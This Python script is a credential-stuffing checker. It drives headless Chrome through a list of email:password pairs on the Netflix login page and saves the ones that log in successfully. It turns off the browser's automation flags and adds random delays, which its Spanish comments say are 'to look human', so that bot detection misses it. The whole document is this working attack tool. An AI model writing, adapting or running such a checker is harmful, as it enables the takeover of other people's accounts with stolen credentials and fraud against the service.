#!/usr/bin/python
import time
import sys
import os
import random
try:
    from progressbar import ProgressBar
    HAS_PROGRESSBAR = True
except ImportError:
    HAS_PROGRESSBAR = False

def check_account(account):
    email, password = account.split(':', 1)
    
    # Configuración de Chrome (headless = invisible)
    from selenium import webdriver
    from selenium.webdriver.chrome.options import Options
    from selenium.webdriver.chrome.service import Service
    from selenium.webdriver.common.by import By
    from selenium.webdriver.support.ui import WebDriverWait
    from selenium.webdriver.support import expected_conditions as EC
    
    chrome_options = Options()
    chrome_options.add_argument("--headless") # Oculto
    chrome_options.add_argument("--disable-blink-features=Automation")
    chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
    
    try:
        driver = webdriver.Chrome(options=chrome_options)
        driver.get("https://www.netflix.com/login")
        time.sleep(2) # Espera a que cargue
        
        # Buscar inputs
        email_input = driver.find_element(By.ID, "email")
        pass_input = driver.find_element(By.ID, "password")
        email_input.clear()
        pass_input.clear()
        email_input.send_keys(email)
        pass_input.send_keys(password)
        
        # Buscar botón
        btn = driver.find_element(By.ID, "signin-btn")
        btn.click()
        
        # Esperar redirección
        time.sleep(5)
        
        # Verificar si llegamos al Home
        url = driver.current_url
        if "browse" in url:
            driver.quit()
            return "WORKING"
        
        # Si llegó a "Enter email" de nuevo, la contraseña es mala
        if "login" in url:
            driver.quit()
            return "DEAD"
            
        driver.quit()
        return "DEAD"
        
    except Exception as e:
        try: driver.quit()
        except: pass
        return "DEAD"

def main():
    accounts_file = "checkAccounts.txt"
    output_file = "workingAccounts.txt"
    
    if not os.path.exists(accounts_file):
        print("Error: No found checkAccounts.txt")
        return

    with open(accounts_file, 'r', encoding='utf-8', errors='ignore') as f:
        accounts = [line.strip() for line in f if line.strip()]

    print(f"Starting check for {len(accounts)} accounts...")
    working = []
    
    if HAS_PROGRESSBAR:
        progress = ProgressBar(maxval=len(accounts)).start()
    else:
        progress = None

    for i, account in enumerate(accounts):
        result = check_account(account)
        
        if result == "WORKING":
            working.append(account)
            print(f"[+] WORKING: {account}")
        
        if HAS_PROGRESSBAR:
            progress.update(i + 1)
        
        # Random sleep para parecer humano (entre 2 y 5 segundos)
        time.sleep(random.uniform(2, 5))

    if HAS_PROGRESSBAR:
        progress.finish()

    with open(output_file, 'w', encoding='utf-8') as f:
        for acc in working:
            f.write(acc + "\n")

    print(f"\nSummary:")
    print(f"Working accounts: {len(working)}")
    print(f"Saved to {output_file}")

if __name__ == "__main__":
    main()